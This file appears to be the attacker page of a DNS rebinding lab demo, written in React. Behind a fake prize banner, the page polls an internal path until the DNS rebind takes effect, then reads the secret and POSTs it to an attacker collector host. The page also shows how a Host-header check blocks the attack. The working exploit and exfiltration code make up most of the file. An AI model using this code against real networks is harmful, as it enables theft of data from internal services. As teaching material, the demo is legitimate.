'use client';

import { useEffect, useRef, useState } from 'react';

// The exploit sends stolen data here. The victim browser resolves collector.lab
// through the lab DNS server, so this reaches the attacker's own collector.
const COLLECTOR_URL = 'http://collector.lab:9000/collect';
const TARGET_PATH = '/internal/secret'; // SAME-ORIGIN relative URL — the whole trick
const POLL_MS = 1500;

type Status = 'delivering' | 'waiting' | 'captured' | 'blocked';
type LogKind = 'info' | 'good' | 'bad' | 'win';
interface LogLine {
  t: string;
  msg: string;
  kind: LogKind;
}

export default function Page() {
  const [status, setStatus] = useState<Status>('delivering');
  const [attempts, setAttempts] = useState(0);
  const [logs, setLogs] = useState<LogLine[]>([]);
  const [secret, setSecret] = useState<any>(null);
  const [origin, setOrigin] = useState('');
  const timer = useRef<any>(null);
  const done = useRef(false);

  function addLog(msg: string, kind: LogKind = 'info') {
    const t = new Date().toLocaleTimeString();
    setLogs((prev) => [{ t, msg, kind }, ...prev].slice(0, 60));
  }

  async function exfiltrate(data: any) {
    try {
      await fetch(COLLECTOR_URL, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(data),
      });
      addLog('Exfiltrated stolen data to attacker collector (collector.lab:9000)', 'win');
    } catch (e: any) {
      addLog('Exfiltration request failed: ' + e.message, 'bad');
    }
  }

  async function poll() {
    if (done.current) return;
    setAttempts((a) => a + 1);
    try {
      const res = await fetch(TARGET_PATH, { cache: 'no-store' });

      if (res.status === 403) {
        done.current = true;
        if (timer.current) clearInterval(timer.current);
        addLog('Internal service answered 403 — Host-header defense is ACTIVE', 'bad');
        addLog('The rebind happened, but the service refused the attacker origin. Attack blocked.', 'bad');
        setStatus('blocked');
        return;
      }

      const json = await res.json();

      if (json.source === 'attacker') {
        setStatus('waiting');
        addLog('Reached the attacker server (DNS still points at attacker). Waiting for rebind…', 'info');
        return;
      }

      if (json.source === 'internal-service') {
        done.current = true;
        if (timer.current) clearInterval(timer.current);
        addLog('DNS REBIND detected — same-origin request now hits the INTERNAL service!', 'good');
        addLog('Same-Origin Policy allowed reading the response (host:port unchanged).', 'good');
        setSecret(json);
        setStatus('captured');
        await exfiltrate(json);
        return;
      }

      addLog('Unexpected response: ' + JSON.stringify(json).slice(0, 120), 'info');
    } catch (e: any) {
      // During the rebind the socket to the old IP can drop — expected.
      addLog('Request failed (likely mid-rebind, retrying)…', 'info');
    }
  }

  async function arm() {
    try {
      await fetch('/api/arm', { method: 'POST' });
      addLog('Armed the malicious DNS: rebind to internal scheduled.', 'info');
    } catch {
      addLog('Could not arm DNS (demo may already be in progress).', 'info');
    }
  }

  useEffect(() => {
    setOrigin(window.location.host);
    addLog('Attacker page loaded. Beginning same-origin polling of ' + TARGET_PATH, 'info');
    (async () => {
      // Arm the rebind while we are still talking to the attacker server.
      await arm();
      // fire immediately, then on an interval
      poll();
      timer.current = setInterval(poll, POLL_MS);
    })();
    return () => {
      if (timer.current) clearInterval(timer.current);
    };
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, []);

  const steps = [
    { n: 1, label: 'Victim loads attacker page (DNS → attacker)', active: true },
    { n: 2, label: 'Exploit polls same-origin ' + TARGET_PATH, active: attempts > 0 },
    { n: 3, label: 'DNS rebinds → request hits internal service', active: status === 'captured' || status === 'blocked' },
    { n: 4, label: 'Secret read & exfiltrated', active: status === 'captured' },
  ];

  return (
    <div style={S.wrap}>
      <div style={S.inner}>
        <div style={S.banner}>
          <span style={{ fontSize: 26 }}>🎁</span>
          <div>
            <div style={{ fontWeight: 800, fontSize: 18 }}>CONGRATULATIONS — You won a free prize!</div>
            <div style={{ color: '#9aa7b8', fontSize: 13 }}>
              (This is the attacker&apos;s page. Behind this harmless-looking site, an exploit is running.)
            </div>
          </div>
        </div>

        <div style={S.originBar}>
          browser origin stays: <b style={{ color: '#7ee787' }}>http://{origin || '…'}</b>
          <span style={{ color: '#9aa7b8' }}> — it never changes, which is why the browser is fooled.</span>
        </div>

        <StatusBadge status={status} attempts={attempts} />

        <div style={S.steps}>
          {steps.map((s) => (
            <div key={s.n} style={{ ...S.step, opacity: s.active ? 1 : 0.4 }}>
              <div style={{ ...S.stepNum, background: s.active ? '#2ea043' : '#30363d' }}>{s.n}</div>
              <div>{s.label}</div>
            </div>
          ))}
        </div>

        {secret && (
          <div style={S.loot}>
            <div style={S.lootHead}>💰 STOLEN FROM INTERNAL SERVICE</div>
            <pre style={S.pre}>{JSON.stringify(secret.secret ?? secret, null, 2)}</pre>
          </div>
        )}

        {status === 'blocked' && (
          <div style={S.blocked}>
            🛡️ <b>Attack blocked.</b> The internal service validated the <code>Host</code> header and
            refused the attacker&apos;s domain. DNS rebinding was defeated.
          </div>
        )}

        <div style={S.logBox}>
          <div style={S.logHead}>exploit log</div>
          {logs.map((l, i) => (
            <div key={i} style={{ ...S.logLine, color: logColor(l.kind) }}>
              <span style={{ color: '#6e7681' }}>{l.t}</span> {l.msg}
            </div>
          ))}
        </div>
      </div>
    </div>
  );
}

function StatusBadge({ status, attempts }: { status: Status; attempts: number }) {
  const map: Record<Status, { text: string; color: string }> = {
    delivering: { text: 'Delivering payload…', color: '#58a6ff' },
    waiting: { text: `Waiting for DNS rebind… (attempt ${attempts})`, color: '#d29922' },
    captured: { text: 'SECRET CAPTURED ✓', color: '#2ea043' },
    blocked: { text: 'ATTACK BLOCKED BY DEFENSE', color: '#f85149' },
  };
  const s = map[status];
  return (
    <div style={{ ...S.badge, borderColor: s.color, color: s.color }}>
      <span style={{ ...S.dot, background: s.color }} /> {s.text}
    </div>
  );
}

function logColor(k: LogKind) {
  return k === 'good' ? '#7ee787' : k === 'win' ? '#2ea043' : k === 'bad' ? '#ff7b72' : '#adbac7';
}

const S: Record<string, any> = {
  wrap: {
    minHeight: '100vh',
    background: '#0d1117',
    color: '#e6edf3',
    fontFamily: 'ui-monospace, SFMono-Regular, Menlo, Consolas, monospace',
    padding: '28px 16px',
  },
  inner: { maxWidth: 760, margin: '0 auto' },
  banner: {
    display: 'flex', gap: 14, alignItems: 'center',
    background: 'linear-gradient(90deg,#2d1b1b,#1a1420)',
    border: '1px solid #3d2a2a', borderRadius: 12, padding: '16px 18px',
  },
  originBar: {
    marginTop: 14, fontSize: 13, background: '#0f141b',
    border: '1px solid #21262d', borderRadius: 8, padding: '10px 12px',
  },
  badge: {
    marginTop: 14, display: 'inline-flex', alignItems: 'center', gap: 10,
    border: '1px solid', borderRadius: 999, padding: '8px 16px', fontWeight: 700, fontSize: 14,
  },
  dot: { width: 9, height: 9, borderRadius: 999, display: 'inline-block' },
  steps: { marginTop: 18, display: 'grid', gap: 8 },
  step: { display: 'flex', gap: 12, alignItems: 'center', fontSize: 14 },
  stepNum: {
    width: 24, height: 24, borderRadius: 999, display: 'flex',
    alignItems: 'center', justifyContent: 'center', fontWeight: 800, fontSize: 13, flexShrink: 0,
  },
  loot: {
    marginTop: 18, border: '1px solid #2ea043', borderRadius: 10, overflow: 'hidden',
    background: '#0b1f12',
  },
  lootHead: { background: '#132d1b', padding: '8px 12px', fontWeight: 800, color: '#7ee787' },
  pre: { margin: 0, padding: 14, fontSize: 12.5, lineHeight: 1.5, whiteSpace: 'pre-wrap', color: '#c8ffd0' },
  blocked: {
    marginTop: 18, border: '1px solid #f85149', background: '#2d1517',
    borderRadius: 10, padding: '14px 16px', fontSize: 14, lineHeight: 1.6,
  },
  logBox: {
    marginTop: 18, background: '#010409', border: '1px solid #21262d',
    borderRadius: 10, padding: 12, maxHeight: 260, overflow: 'auto',
  },
  logHead: { color: '#6e7681', fontSize: 11, textTransform: 'uppercase', letterSpacing: 1, marginBottom: 8 },
  logLine: { fontSize: 12.5, lineHeight: 1.7 },
};
